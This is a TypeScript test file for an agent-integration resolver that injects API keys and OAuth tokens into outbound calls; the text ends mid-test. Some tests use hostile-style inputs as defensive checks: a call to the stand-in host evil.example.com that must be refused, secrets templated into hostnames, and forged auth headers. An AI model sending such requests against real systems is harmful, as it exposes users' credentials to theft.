// SPDX-License-Identifier: Apache-2.0
// Copyright 2026 Appstrate

import { describe, it, expect } from "bun:test";
import { mkdtemp, realpath, rm, writeFile } from "node:fs/promises";
import { tmpdir } from "node:os";
import { join } from "node:path";
import type { Tool } from "@afps-spec/types";
import {
  LocalIntegrationResolver,
  RemoteAppstrateIntegrationResolver,
  readIntegrationRefs,
  readApiCallIntegrationMetas,
  STREAMING_THRESHOLD,
  type Bundle,
  type BundlePackage,
  type RunEvent,
  type ToolContext,
} from "../../src/resolvers/index.ts";
import type { ApiCallFailureError } from "../../src/errors.ts";
// Package-internal, deliberately not on the `resolvers` barrel.
import { apiCallToolName } from "../../src/resolvers/integration-api-call.ts";
import {
  BUNDLE_FORMAT_VERSION,
  bundleIntegrity,
  computeRecordEntries,
  recordIntegrity,
  serializeRecord,
  type PackageIdentity,
} from "../../src/bundle/index.ts";

const enc = new TextEncoder();

function makePackage(
  name: `@${string}/${string}`,
  version: string,
  type: "agent" | "integration",
  files: Record<string, string>,
  extraManifest: Record<string, unknown> = {},
): BundlePackage {
  const identity = `${name}@${version}` as PackageIdentity;
  const manifest = { name, version, type, ...extraManifest };
  const filesMap = new Map<string, Uint8Array>();
  filesMap.set("manifest.json", enc.encode(JSON.stringify(manifest)));
  for (const [k, v] of Object.entries(files)) filesMap.set(k, enc.encode(v));
  const integrity = recordIntegrity(serializeRecord(computeRecordEntries(filesMap)));
  return { identity, manifest, files: filesMap, integrity };
}

function makeBundle(root: BundlePackage, deps: BundlePackage[] = []): Bundle {
  const packages = new Map<PackageIdentity, BundlePackage>();
  packages.set(root.identity, root);
  for (const d of deps) packages.set(d.identity, d);
  const pkgIndex = new Map<PackageIdentity, { path: string; integrity: string }>();
  for (const p of packages.values()) {
    pkgIndex.set(p.identity, {
      path: `packages/${(p.manifest as { name: string }).name}/${(p.manifest as { version: string }).version}/`,
      integrity: p.integrity,
    });
  }
  return {
    bundleFormatVersion: BUNDLE_FORMAT_VERSION,
    root: root.identity,
    packages,
    integrity: bundleIntegrity(pkgIndex),
  };
}

function makeCtx(): { ctx: ToolContext; events: RunEvent[] } {
  const events: RunEvent[] = [];
  return {
    events,
    ctx: {
      emit: (e) => {
        events.push(e);
      },
      workspace: "/tmp",
      runId: "run_test",
      toolCallId: "call_1",
      signal: new AbortController().signal,
    },
  };
}

/** apiCall integration manifest helper (api_key auth with delivery.http). */
function apiKeyIntegrationManifest(
  _name: `@${string}/${string}`,
  opts: {
    authorizedUris?: string[];
    allowAllUris?: boolean;
    headerName?: string;
    headerPrefix?: string;
    allowServerOverride?: boolean;
  } = {},
) {
  return {
    integration: {
      schema_version: "0.1",
      type: "integration",
      source: { kind: "none" },
      _meta: { "dev.appstrate/api": { auths: { main: {} } } },
      auths: {
        main: {
          type: "api_key",
          authorized_uris: opts.authorizedUris ?? ["https://api.acme.com/**"],
          ...(opts.allowAllUris ? { allow_all_uris: true } : {}),
          credentials: { schema: {} },
          delivery: {
            http: {
              in: "header",
              name: opts.headerName ?? "X-Api-Key",
              ...(opts.headerPrefix !== undefined ? { prefix: opts.headerPrefix } : {}),
              value: "{$credential.api_key}",
              ...(opts.allowServerOverride ? { allow_server_override: true } : {}),
            },
          },
        },
      },
    },
  };
}

describe("readIntegrationRefs", () => {
  it("reads dependencies.integrations as { name, version }[]", () => {
    const root = makePackage(
      "@acme/agent",
      "1.0.0",
      "agent",
      {},
      {
        dependencies: { integrations: { "@acme/api": "^1.0.0", "@x/y": "2.0.0" } },
      },
    );
    const bundle = makeBundle(root);
    const refs = readIntegrationRefs(bundle);
    expect(refs).toEqual([
      { name: "@acme/api", version: "^1.0.0" },
      { name: "@x/y", version: "2.0.0" },
    ]);
  });

  it("returns [] when no integrations declared", () => {
    const root = makePackage("@acme/agent", "1.0.0", "agent", {});
    expect(readIntegrationRefs(makeBundle(root))).toEqual([]);
  });

  it("reads AFPS §4.1 semver-string integration deps", () => {
    const root = makePackage(
      "@acme/agent",
      "1.0.0",
      "agent",
      {},
      {
        dependencies: {
          integrations: {
            "@acme/api": "^1.0.0",
            "@acme/other": "^2.0.0",
          },
        },
        integrations_configuration: {
          "@acme/other": { scopes: ["s1"], auth_key: "oauth" },
        },
      },
    );
    const refs = readIntegrationRefs(makeBundle(root));
    expect(refs).toEqual([
      { name: "@acme/api", version: "^1.0.0" },
      { name: "@acme/other", version: "^2.0.0" },
    ]);
  });

  it("skips integration deps with non-string and missing `version`", () => {
    const root = makePackage(
      "@acme/agent",
      "1.0.0",
      "agent",
      {},
      {
        dependencies: {
          integrations: {
            "@acme/ok": "^1.0.0",
            "@acme/bad-no-version": { scopes: ["s"] },
            "@acme/bad-typed": 42,
          } as unknown as Record<string, unknown>,
        },
      },
    );
    const refs = readIntegrationRefs(makeBundle(root));
    expect(refs).toEqual([{ name: "@acme/ok", version: "^1.0.0" }]);
  });
});

describe("readApiCallIntegrationMetas", () => {
  it("projects authKey, authType, authorizedUris, delivery.http from the manifest", () => {
    const root = makePackage("@acme/agent", "1.0.0", "agent", {});
    const integ = makePackage(
      "@acme/api",
      "1.0.0",
      "integration",
      {},
      apiKeyIntegrationManifest("@acme/api").integration,
    );
    const bundle = makeBundle(root, [integ]);
    const metas = readApiCallIntegrationMetas(bundle, { name: "@acme/api", version: "^1" });
    expect(metas).toHaveLength(1);
    const meta = metas[0]!;
    expect(meta.authKey).toBe("main");
    expect(meta.authType).toBe("api_key");
    expect(meta.authorizedUris).toEqual(["https://api.acme.com/**"]);
    expect(meta.allowAllUris).toBe(false);
    expect(meta.http?.name).toBe("X-Api-Key");
    expect(apiCallToolName(meta)).toBe("acme_api__api_call");
  });

  it("returns [] for an integration with no apiCall (pure MCP server)", () => {
    const root = makePackage("@acme/agent", "1.0.0", "agent", {});
    const integ = makePackage(
      "@acme/mcp",
      "1.0.0",
      "integration",
      {},
      {
        schema_version: "0.1",
        type: "integration",
        source: {
          kind: "local",
          server: {
            type: "node",
            entry_point: "server/index.js",
            mcp_config: { command: "node", args: ["server/index.js"] },
          },
        },
        auths: {
          main: {
            type: "oauth2",
            authorized_uris: ["https://x/**"],
            delivery: {
              http: {
                in: "header",
                name: "Authorization",
                prefix: "Bearer ",
                value: "{$credential.access_token}",
              },
            },
          },
        },
      },
    );
    const bundle = makeBundle(root, [integ]);
    expect(readApiCallIntegrationMetas(bundle, { name: "@acme/mcp", version: "^1" })).toEqual([]);
  });

  it("resolves the auth named by the api_call _meta block", () => {
    const root = makePackage("@acme/agent", "1.0.0", "agent", {});
    const integ = makePackage(
      "@acme/api",
      "1.0.0",
      "integration",
      {},
      {
        schema_version: "0.1",
        type: "integration",
        source: { kind: "none" },
        _meta: { "dev.appstrate/api": { auths: { only: {} } } },
        auths: {
          only: {
            type: "api_key",
            authorized_uris: ["https://api.acme.com/**"],
            delivery: {
              http: { in: "header", name: "X-Api-Key", value: "{$credential.api_key}" },
            },
          },
        },
      },
    );
    const bundle = makeBundle(root, [integ]);
    const metas = readApiCallIntegrationMetas(bundle, { name: "@acme/api", version: "^1" });
    expect(metas[0]!.authKey).toBe("only");
  });

  it("emits one meta per opted-in auth with api_call__{authToken} tool names (multi-auth)", () => {
    const root = makePackage("@acme/agent", "1.0.0", "agent", {});
    const integ = makePackage(
      "@acme/multi",
      "1.0.0",
      "integration",
      {},
      {
        schema_version: "0.1",
        type: "integration",
        source: { kind: "none" },
        _meta: { "dev.appstrate/api": { auths: { main: {}, alt: {} } } },
        auths: {
          main: {
            type: "api_key",
            authorized_uris: ["https://api.acme.com/**"],
            delivery: {
              http: { in: "header", name: "X-Api-Key", value: "{$credential.api_key}" },
            },
          },
          alt: {
            type: "api_key",
            authorized_uris: ["https://alt.acme.com/**"],
            delivery: {
              http: { in: "header", name: "X-Alt-Key", value: "{$credential.api_key}" },
            },
          },
        },
      },
    );
    const bundle = makeBundle(root, [integ]);
    const metas = readApiCallIntegrationMetas(bundle, { name: "@acme/multi", version: "^1" });
    expect(metas).toHaveLength(2);
    expect(metas.map((m) => m.toolName).sort()).toEqual(["api_call__alt", "api_call__main"]);
    expect(metas.map((m) => apiCallToolName(m)).sort()).toEqual([
      "acme_multi__api_call__alt",
      "acme_multi__api_call__main",
    ]);
  });

  it("matches platform naming for long auth keys and long package namespaces", () => {
    const packageName = "@scope-with-long-name/integration-with-long-name";
    const longAuthKey = "authentication_key_that_is_valid_but_long";
    const auth = (host: string) => ({
      type: "api_key",
      authorized_uris: [`https://${host}/**`],
      delivery: {
        http: { in: "header", name: "X-Api-Key", value: "{$credential.api_key}" },
      },
    });
    const root = makePackage("@acme/agent", "1.0.0", "agent", {});
    const integ = makePackage(
      packageName,
      "1.0.0",
      "integration",
      {},
      {
        schema_version: "0.1",
        type: "integration",
        source: { kind: "none" },
        _meta: {
          "dev.appstrate/api": { auths: { short: {}, [longAuthKey]: {} } },
        },
        auths: {
          short: auth("short.example.com"),
          [longAuthKey]: auth("long.example.com"),
        },
      },
    );
    const bundle = makeBundle(root, [integ]);
    const meta = readApiCallIntegrationMetas(bundle, { name: packageName, version: "^1" }).find(
      (entry) => entry.authKey === longAuthKey,
    )!;

    expect(meta.namespace).toBe("scope_with_long_name");
    expect(meta.toolName).toBe("api_call__h0a0593260c3968fd8");
    expect(apiCallToolName(meta).length).toBeLessThanOrEqual(56);
  });

  // ── delivery.http projection ──
  // The `delivery.http.value` template reaches `HttpDeliveryConfig.valueFrom`
  // verbatim, in the one `{$credential.<field>}` grammar the resolver renders.

  it("carries a single {$credential.field} as a template", () => {
    const root = makePackage("@acme/agent", "1.0.0", "agent", {});
    const integ = makePackage(
      "@acme/api",
      "1.0.0",
      "integration",
      {},
      apiKeyIntegrationManifest("@acme/api").integration,
    );
    const bundle = makeBundle(root, [integ]);
    const meta = readApiCallIntegrationMetas(bundle, { name: "@acme/api", version: "^1" })[0]!;
    expect(meta.http?.valueFrom).toEqual({ template: "{$credential.api_key}" });
  });

  it("keeps encoding=base64 as a { template, encoding } valueFrom", () => {
    const root = makePackage("@acme/agent", "1.0.0", "agent", {});
    const integ = makePackage(
      "@acme/b64",
      "1.0.0",
      "integration",
      {},
      {
        schema_version: "0.1",
        type: "integration",
        source: { kind: "none" },
        _meta: { "dev.appstrate/api": { auths: { main: {} } } },
        auths: {
          main: {
            type: "api_key",
            authorized_uris: ["https://api.acme.com/**"],
            delivery: {
              http: {
                in: "header",
                name: "Authorization",
                value: "{$credential.api_key}",
                encoding: "base64",
              },
            },
          },
        },
      },
    );
    const bundle = makeBundle(root, [integ]);
    const meta = readApiCallIntegrationMetas(bundle, { name: "@acme/b64", version: "^1" })[0]!;
    expect(meta.http?.valueFrom).toEqual({ template: "{$credential.api_key}", encoding: "base64" });
  });

  it("carries a value with two {$credential.*} refs verbatim", () => {
    const root = makePackage("@acme/agent", "1.0.0", "agent", {});
    const integ = makePackage(
      "@acme/basic",
      "1.0.0",
      "integration",
      {},
      {
        schema_version: "0.1",
        type: "integration",
        source: { kind: "none" },
        _meta: { "dev.appstrate/api": { auths: { main: {} } } },
        auths: {
          main: {
            type: "basic",
            authorized_uris: ["https://api.acme.com/**"],
            delivery: {
              http: {
                in: "header",
                name: "Authorization",
                prefix: "Basic ",
                value: "{$credential.username}:{$credential.password}",
              },
            },
          },
        },
      },
    );
    const bundle = makeBundle(root, [integ]);
    const meta = readApiCallIntegrationMetas(bundle, { name: "@acme/basic", version: "^1" })[0]!;
    expect(meta.http?.valueFrom).toEqual({
      template: "{$credential.username}:{$credential.password}",
    });
  });
});

describe("LocalIntegrationResolver", () => {
  it("allocates colliding projected namespaces with the same suffix contract as McpHost", async () => {
    const first = "@scope-with-long-name/integration-one" as const;
    const second = "@scope-with-long-name/integration-two" as const;
    const root = makePackage("@acme/agent", "1.0.0", "agent", {});
    const packages = [first, second].map((name) =>
      makePackage(name, "1.0.0", "integration", {}, apiKeyIntegrationManifest(name).integration),
    );
    const bundle = makeBundle(root, packages);
    const resolver = new LocalIntegrationResolver({
      creds: {
        version: 1,
        integrations: {
          [first]: { fields: { api_key: "first" } },
          [second]: { fields: { api_key: "second" } },
        },
      },
    });

    const tools = await resolver.resolve(
      [
        { name: first, version: "^1" },
        { name: second, version: "^1" },
      ],
      bundle,
    );
    expect(tools.map((tool) => tool.name)).toEqual([
      "scope_with_long_name__api_call",
      "scope_with_long_name_2__api_call",
    ]);
  });

  it("injects the api_key header via the manifest delivery.http plan", async () => {
    const calls: { url: string; init: RequestInit }[] = [];
    const root = makePackage("@acme/agent", "1.0.0", "agent", {});
    const integ = makePackage(
      "@acme/api",
      "1.0.0",
      "integration",
      {},
      apiKeyIntegrationManifest("@acme/api").integration,
    );
    const bundle = makeBundle(root, [integ]);
    const resolver = new LocalIntegrationResolver({
      resolveHost: async () => ["203.0.113.7"],
      creds: { version: 1, integrations: { "@acme/api": { fields: { api_key: "secret" } } } },
      fetch: ((url: string, init: RequestInit) => {
        calls.push({ url, init });
        return Promise.resolve(new Response("{}", { status: 200 }));
      }) as typeof fetch,
    });
    const tools = await resolver.resolve([{ name: "@acme/api", version: "^1" }], bundle);
    expect(tools).toHaveLength(1);
    expect(tools[0]!.name).toBe("acme_api__api_call");
    const { ctx } = makeCtx();
    await tools[0]!.execute({ method: "GET", target: "https://api.acme.com/v1/me" }, ctx);
    const h = Object.fromEntries(new Headers(calls[0]!.init.headers));
    expect(h["x-api-key"]).toBe("secret");
  });

  it("raises RESOLVER_HEADER_INVALID, unsent, on an agent header that is no HTTP field value", async () => {
    let calls = 0;
    const integ = makePackage(
      "@acme/api",
      "1.0.0",
      "integration",
      {},
      apiKeyIntegrationManifest("@acme/api").integration,
    );
    const resolver = new LocalIntegrationResolver({
      resolveHost: async () => ["203.0.113.7"],
      creds: { version: 1, integrations: { "@acme/api": { fields: { api_key: "secret" } } } },
      fetch: (() => {
        calls += 1;
        return Promise.resolve(new Response("{}", { status: 200 }));
      }) as unknown as typeof fetch,
    });
    const [tool] = await resolver.resolve(
      [{ name: "@acme/api", version: "^1" }],
      makeBundle(makePackage("@acme/agent", "1.0.0", "agent", {}), [integ]),
    );
    const { ctx } = makeCtx();
    const call = tool!.execute(
      { method: "GET", target: "https://api.acme.com/v1/me", headers: { "X-Custom": "a\u0001b" } },
      ctx,
    );
    await expect(call).rejects.toMatchObject({ code: "RESOLVER_HEADER_INVALID" });
    expect(calls).toBe(0);
  });

  it("sends one multipart Content-Type, its own boundary, whatever the agent's spelling", async () => {
    const calls: { url: string; init: RequestInit }[] = [];
    const integ = makePackage(
      "@acme/api",
      "1.0.0",
      "integration",
      {},
      apiKeyIntegrationManifest("@acme/api").integration,
    );
    const resolver = new LocalIntegrationResolver({
      resolveHost: async () => ["203.0.113.7"],
      creds: { version: 1, integrations: { "@acme/api": { fields: { api_key: "secret" } } } },
      fetch: ((url: string, init: RequestInit) => {
        calls.push({ url, init });
        return Promise.resolve(new Response("{}", { status: 200 }));
      }) as typeof fetch,
    });
    const [tool] = await resolver.resolve(
      [{ name: "@acme/api", version: "^1" }],
      makeBundle(makePackage("@acme/agent", "1.0.0", "agent", {}), [integ]),
    );
    const { ctx } = makeCtx();
    await tool!.execute(
      {
        method: "POST",
        target: "https://api.acme.com/v1/upload",
        headers: { "content-type": "multipart/form-data; boundary=agent" },
        body: { multipart: [{ name: "a", value: "1" }] },
      },
      ctx,
    );
    const contentType = new Headers(calls[0]!.init.headers).get("content-type")!;
    expect(contentType).toStartWith("multipart/form-data; boundary=");
    expect(contentType).not.toContain("boundary=agent");
    expect(contentType).not.toContain(",");
  });

  it("sends a .json file body as JSON, unless the agent types it, and no other file", async () => {
    const workspace = await realpath(await mkdtemp(join(tmpdir(), "afps-local-json-")));
    const sent: (string | null)[] = [];
    const integ = makePackage(
      "@acme/api",
      "1.0.0",
      "integration",
      {},
      apiKeyIntegrationManifest("@acme/api").integration,
    );
    const resolver = new LocalIntegrationResolver({
      resolveHost: async () => ["203.0.113.7"],
      creds: { version: 1, integrations: { "@acme/api": { fields: { api_key: "secret" } } } },
      fetch: ((_url: string, init: RequestInit) => {
        sent.push(new Headers(init.headers).get("content-type"));
        return Promise.resolve(new Response("{}", { status: 200 }));
      }) as typeof fetch,
    });
    const [tool] = await resolver.resolve(
      [{ name: "@acme/api", version: "^1" }],
      makeBundle(makePackage("@acme/agent", "1.0.0", "agent", {}), [integ]),
    );
    try {
      await writeFile(join(workspace, "record.json"), '{"a":1}');
      await writeFile(join(workspace, "rows.csv"), "a,b");
      const ctx = { ...makeCtx().ctx, workspace };
      const call = { method: "POST", target: "https://api.acme.com/v1/records" };
      await tool!.execute({ ...call, body: { fromFile: "record.json" } }, ctx);
      const headers = { "content-type": "application/vnd.api+json" };
      await tool!.execute({ ...call, headers, body: { fromFile: "record.json" } }, ctx);
      await tool!.execute({ ...call, body: { fromFile: "rows.csv" } }, ctx);
      expect(sent).toEqual(["application/json", "application/vnd.api+json", null]);
    } finally {
      await rm(workspace, { recursive: true, force: true });
    }
  });

  it("bounds the upstream call by the shared deadline combined with the tool signal", async () => {
    let sent: AbortSignal | undefined;
    const integ = makePackage(
      "@acme/api",
      "1.0.0",
      "integration",
      {},
      apiKeyIntegrationManifest("@acme/api").integration,
    );
    const resolver = new LocalIntegrationResolver({
      resolveHost: async () => ["203.0.113.7"],
      creds: { version: 1, integrations: { "@acme/api": { fields: { api_key: "secret" } } } },
      fetch: ((_url: string, init: RequestInit) => {
        sent = init.signal ?? undefined;
        return Promise.resolve(new Response("{}", { status: 200 }));
      }) as typeof fetch,
    });
    const tools = await resolver.resolve(
      [{ name: "@acme/api", version: "^1" }],
      makeBundle(makePackage("@acme/agent", "1.0.0", "agent", {}), [integ]),
    );
    const toolAbort = new AbortController();
    const { ctx } = makeCtx();
    await tools[0]!.execute(
      { method: "GET", target: "https://api.acme.com/v1/me" },
      { ...ctx, signal: toolAbort.signal },
    );
    expect(sent).not.toBe(toolAbort.signal);
    toolAbort.abort();
    expect(sent!.aborted).toBe(true);
  });

  it("rethrows the caller's own abort untouched, not as an api_call failure", async () => {
    const integ = makePackage(
      "@acme/api",
      "1.0.0",
      "integration",
      {},
      apiKeyIntegrationManifest("@acme/api").integration,
    );
    const toolAbort = new AbortController();
    const resolver = new LocalIntegrationResolver({
      resolveHost: async () => ["203.0.113.7"],
      creds: { version: 1, integrations: { "@acme/api": { fields: { api_key: "secret" } } } },
      fetch: ((_url: string, init: RequestInit) =>
        new Promise<Response>((_resolve, reject) => {
          init.signal!.addEventListener("abort", () => reject(init.signal!.reason));
          toolAbort.abort();
        })) as typeof fetch,
    });
    const tools = await resolver.resolve(
      [{ name: "@acme/api", version: "^1" }],
      makeBundle(makePackage("@acme/agent", "1.0.0", "agent", {}), [integ]),
    );
    const { ctx } = makeCtx();
    const err = await tools[0]!
      .execute(
        { method: "GET", target: "https://api.acme.com/v1/me" },
        { ...ctx, signal: toolAbort.signal },
      )
      .then(
        () => null,
        (e: unknown) => e as Error,
      );
    expect(err).toBe(toolAbort.signal.reason);
    expect(err?.name).toBe("AbortError");
  });

  it("injects oauth2 Bearer by default and substitutes {{var}} in the URL", async () => {
    const calls: { url: string; init: RequestInit }[] = [];
    const root = makePackage("@acme/agent", "1.0.0", "agent", {});
    const integ = makePackage(
      "@acme/oauth",
      "1.0.0",
      "integration",
      {},
      {
        schema_version: "0.1",
        type: "integration",
        source: { kind: "none" },
        _meta: { "dev.appstrate/api": { auths: { main: {} } } },
        auths: {
          main: {
            type: "oauth2",
            authorization_endpoint: "https://x/auth",
            token_endpoint: "https://x/token",
            authorized_uris: ["https://{{subdomain}}.acme.com/**", "https://eu.acme.com/**"],
            delivery: {
              http: {
                in: "header",
                name: "Authorization",
                prefix: "Bearer ",
                value: "{$credential.access_token}",
              },
            },
          },
        },
      },
    );
    const bundle = makeBundle(root, [integ]);
    const resolver = new LocalIntegrationResolver({
      resolveHost: async () => ["203.0.113.7"],
      creds: {
        version: 1,
        integrations: {
          "@acme/oauth": { fields: { access_token: "tok", subdomain: "eu" } },
        },
      },
      fetch: ((url: string, init: RequestInit) => {
        calls.push({ url, init });
        return Promise.resolve(new Response("{}", { status: 200 }));
      }) as typeof fetch,
    });
    const tools = await resolver.resolve([{ name: "@acme/oauth", version: "^1" }], bundle);
    const { ctx } = makeCtx();
    await tools[0]!.execute({ method: "GET", target: "https://{{subdomain}}.acme.com/me" }, ctx);
    expect(calls[0]!.url).toBe("https://eu.acme.com/me");
    const h = Object.fromEntries(new Headers(calls[0]!.init.headers));
    expect(h["authorization"]).toBe("Bearer tok");
  });

  it("enforces authorizedUris from the manifest (no allowAllUris)", async () => {
    const root = makePackage("@acme/agent", "1.0.0", "agent", {});
    const integ = makePackage(
      "@acme/api",
      "1.0.0",
      "integration",
      {},
      apiKeyIntegrationManifest("@acme/api").integration,
    );
    const bundle = makeBundle(root, [integ]);
    const resolver = new LocalIntegrationResolver({
      resolveHost: async () => ["203.0.113.7"],
      creds: { version: 1, integrations: { "@acme/api": { fields: { api_key: "secret" } } } },
      fetch: (() =>
        Promise.resolve(new Response("{}", { status: 200 }))) as unknown as typeof fetch,
    });
    const tools = await resolver.resolve([{ name: "@acme/api", version: "^1" }], bundle);
    const { ctx } = makeCtx();
    await expect(
      tools[0]!.execute({ method: "GET", target: "https://evil.example.com/x" }, ctx),
    ).rejects.toThrow(/not in authorized_uris/);
  });

  it("scrubs a templated secret from the host of an unresolvable-target refusal", async () => {
    const root = makePackage("@acme/agent", "1.0.0", "agent", {});
    const integ = makePackage(
      "@acme/api",
      "1.0.0",
      "integration",
      {},
      apiKeyIntegrationManifest("@acme/api", { authorizedUris: ["https://*.api-us1.com/**"] })
        .integration,
    );
    const bundle = makeBundle(root, [integ]);
    const secret = "SeCrEtKey42";
    const resolver = new LocalIntegrationResolver({
      resolveHost: async () => [],
      creds: { version: 1, integrations: { "@acme/api": { fields: { api_key: secret } } } },
      fetch: (() =>
        Promise.resolve(new Response("{}", { status: 200 }))) as unknown as typeof fetch,
    });
    const tools = await resolver.resolve([{ name: "@acme/api", version: "^1" }], bundle);
    const { ctx } = makeCtx();
    const err = await tools[0]!
      .execute({ method: "GET", target: "https://{{api_key}}.api-us1.com/" }, ctx)
      .then(
        () => null,
        (e: unknown) => e as Error,
      );
    expect(err?.message).toContain("could not be resolved");
    expect(err!.message).not.toContain(secret);
    expect(err!.message).not.toContain(secret.toLowerCase());
    expect((err as ApiCallFailureError).details?.target).toBe("https://{{api_key}}.api-us1.com/");
  });

  it("does not scrub a guessed credential value from the host of an untemplated call", async () => {
    const root = makePackage("@acme/agent", "1.0.0", "agent", {});
    const integ = makePackage(
      "@acme/api",
      "1.0.0",
      "integration",
      {},
      apiKeyIntegrationManifest("@acme/api", { authorizedUris: ["https://*.api-us1.com/**"] })
        .integration,
    );
    const resolver = new LocalIntegrationResolver({
      resolveHost: async () => [],
      creds: {
        version: 1,
        integrations: { "@acme/api": { fields: { api_key: "k", username: "jdoe" } } },
      },
      fetch: (() =>
        Promise.resolve(new Response("{}", { status: 200 }))) as unknown as typeof fetch,
    });
    const tools = await resolver.resolve(
      [{ name: "@acme/api", version: "^1" }],
      makeBundle(root, [integ]),
    );
    const { ctx } = makeCtx();
    // A matching guess must read exactly like a non-matching one.
    for (const guess of ["jdoe", "alice"]) {
      const err = await tools[0]!
        .execute({ method: "GET", target: `https://${guess}.api-us1.com/` }, ctx)
        .then(
          () => null,
          (e: unknown) => e as Error,
        );
      expect(err?.message).toContain(`(${guess}.api-us1.com)`);
    }
  });

  it("scrubs the substituted secret from a transport error and its event", async () => {
    const root = makePackage("@acme/agent", "1.0.0", "agent", {});
    const integ = makePackage(
      "@acme/api",
      "1.0.0",
      "integration",
      {},
      apiKeyIntegrationManifest("@acme/api").integration,
    );
    const secret = "SeCrEt loop/42";
    const encoded = encodeURIComponent(secret);
    for (const fetchImpl of [
      // Redirect loop on an allowlisted host: the budget error names the start URL.
      (u: string) => Promise.resolve(new Response(null, { status: 302, headers: { location: u } })),
      // Bun-shaped fetch error: full URL in the message and on `.path`.
      (u: string) =>
        Promise.reject(
          Object.assign(new Error(`Unable to connect. Is the computer able to access ${u}?`), {
            code: "ConnectionRefused",
            path: u,
          }),
        ),
    ]) {
      const resolver = new LocalIntegrationResolver({
        resolveHost: async () => ["203.0.113.7"],
        creds: { version: 1, integrations: { "@acme/api": { fields: { api_key: secret } } } },
        fetch: fetchImpl as unknown as typeof fetch,
      });
      const tools = await resolver.resolve(
        [{ name: "@acme/api", version: "^1" }],
        makeBundle(root, [integ]),
      );
      const { ctx, events } = makeCtx();
      const err = await tools[0]!
        .execute({ method: "GET", target: "https://api.acme.com/v1?key={{api_key}}" }, ctx)
        .then(
          () => null,
          (e: unknown) => e as Error,
        );
      expect(err?.message).toContain("api.acme.com");
      const seen = JSON.stringify({ message: err!.message, err, events });
      for (const leaked of [secret, encoded, "SeCrEt", "loop%2F42"]) {
        expect(seen).not.toContain(leaked);
      }
    }
  });

  it("strips a caller-supplied header of the same name (allowServerOverride default false)", async () => {
    const calls: { url: string; init: RequestInit }[] = [];
    const root = makePackage("@acme/agent", "1.0.0", "agent", {});
    const integ = makePackage(
      "@acme/api",
      "1.0.0",
      "integration",
      {},
      apiKeyIntegrationManifest("@acme/api").integration,
    );
    const bundle = makeBundle(root, [integ]);
    const resolver = new LocalIntegrationResolver({
      resolveHost: async () => ["203.0.113.7"],
      creds: { version: 1, integrations: { "@acme/api": { fields: { api_key: "real" } } } },
      fetch: ((url: string, init: RequestInit) => {
        calls.push({ url, init });
        return Promise.resolve(new Response("{}", { status: 200 }));
      }) as typeof fetch,
    });
    const tools = await resolver.resolve([{ name: "@acme/api", version: "^1" }], bundle);
    const { ctx } = makeCtx();
    await tools[0]!.execute(
      {
        method: "GET",
        target: "https://api.acme.com/v1/me",
        headers: { "x-api-key": "forged", authorization: "Bearer unrelated" },
      },
      ctx,
    );
    const h = Object.fromEntries(new Headers(calls[0]!.init.headers));
    // Only the injected value survives.
    const apiKeyHeaders = Object.entries(h).filter(([k]) => k.toLowerCase() === "x-api-key");
    expect(apiKeyHeaders).toHaveLength(1);
    expect(apiKeyHeaders[0]![1]).toBe("real");
    expect(Object.keys(h).some((key) => key.toLowerCase() === "authorization")).toBe(false);
  });

  it("preserves a case-insensitive caller header only when allowServerOverride is true", async () => {
    const calls: { url: string; init: RequestInit }[] = [];
    const root = makePackage("@acme/agent", "1.0.0", "agent", {});
    const integ = makePackage(
      "@acme/api",
      "1.0.0",
      "integration",
      {},
      apiKeyIntegrationManifest("@acme/api", {
        headerName: "Authorization",
        headerPrefix: "Bearer ",
        allowServerOverride: true,
      }).integration,
    );
    const resolver = new LocalIntegrationResolver({
      resolveHost: async () => ["203.0.113.7"],
      creds: { version: 1, integrations: { "@acme/api": { fields: { api_key: "server" } } } },
      fetch: ((url: string, init: RequestInit) => {
        calls.push({ url, init });
        return Promise.resolve(new Response("{}", { status: 200 }));
      }) as typeof fetch,
    });
    const tools = await resolver.resolve(
      [{ name: "@acme/api", version: "^1" }],
      makeBundle(root, [integ]),
    );
    const { ctx } = makeCtx();
    await tools[0]!.execute(
      {
        method: "GET",
        target: "https://api.acme.com/v1/me",
        headers: { authorization: "Bearer caller" },
      },
      ctx,
    );
    expect(Object.fromEntries(new Headers(calls[0]!.init.headers))).toEqual({
      authorization: "Bearer caller",
    });
  });

  it("repairs `Bearer{{field}}` in a kept Authorization header, as the platform and the sidecar do", async () => {
    const calls: { url: string; init: RequestInit }[] = [];
    const root = makePackage("@acme/agent", "1.0.0", "agent", {});
    const integ = makePackage(
      "@acme/api",
      "1.0.0",
      "integration",
      {},
      apiKeyIntegrationManifest("@acme/api", {
        headerName: "Authorization",
        headerPrefix: "Bearer ",
        allowServerOverride: true,
      }).integration,
    );
    const resolver = new LocalIntegrationResolver({
      resolveHost: async () => ["203.0.113.7"],
      creds: {
        version: 1,
        integrations: { "@acme/api": { fields: { api_key: "server", alt: "other" } } },
      },
      fetch: ((url: string, init: RequestInit) => {
        calls.push({ url, init });
        return Promise.resolve(new Response("{}", { status: 200 }));
      }) as typeof fetch,
    });
    const tools = await resolver.resolve(
      [{ name: "@acme/api", version: "^1" }],
      makeBundle(root, [integ]),
    );
    const { ctx } = makeCtx();
    await tools[0]!.execute(
      {
        method: "GET",
        target: "https://api.acme.com/v1/me",
        // Not the injected field: the caller's value is what must reach the wire.
        headers: { authorization: "Bearer{{alt}}" },
      },
      ctx,
    );
    expect(Object.fromEntries(new Headers(calls[0]!.init.headers))).toEqual({
      authorization: "Bearer other",
    });
  });

  it("honours an explicit injection override from the creds file", async () => {
    const calls: { url: string; init: RequestInit }[] = [];
    const root = makePackage("@acme/agent", "1.0.0", "agent", {});
    const integ = makePackage(
      "@acme/api",
      "1.0.0",
      "integration",
      {},
      apiKeyIntegrationManifest("@acme/api").integration,
    );
    const bundle = makeBundle(root, [integ]);
    const resolver = new LocalIntegrationResolver({
      resolveHost: async () => ["203.0.113.7"],
      creds: {
        version: 1,
        integrations: {
          "@acme/api": {
            fields: { api_key: "secret" },
            injection: { headerName: "Authorization", headerPrefix: "Token " },
          },
        },
      },
      fetch: ((url: string, init: RequestInit) => {
        calls.push({ url, init });
        return Promise.resolve(new Response("{}", { status: 200 }));
      }) as typeof fetch,
    });
    const tools = await resolver.resolve([{ name: "@acme/api", version: "^1" }], bundle);
    const { ctx } = makeCtx();
    await tools[0]!.execute({ method: "GET", target: "https://api.acme.com/v1/me" }, ctx);
    const h = Object.fromEntries(new Headers(calls[0]!.init.headers));
    expect(h["authorization"]).toBe("Token secret");
  });

  // The creds file is hand-authored and never passes through a manifest
  // validator, so the install-time bare-auth-scheme gate cannot see it. These
  // pin the load-time twin (`assertUsableCredsFile`).
  it("refuses a bare auth-scheme headerPrefix in the creds file, naming the fix", () => {
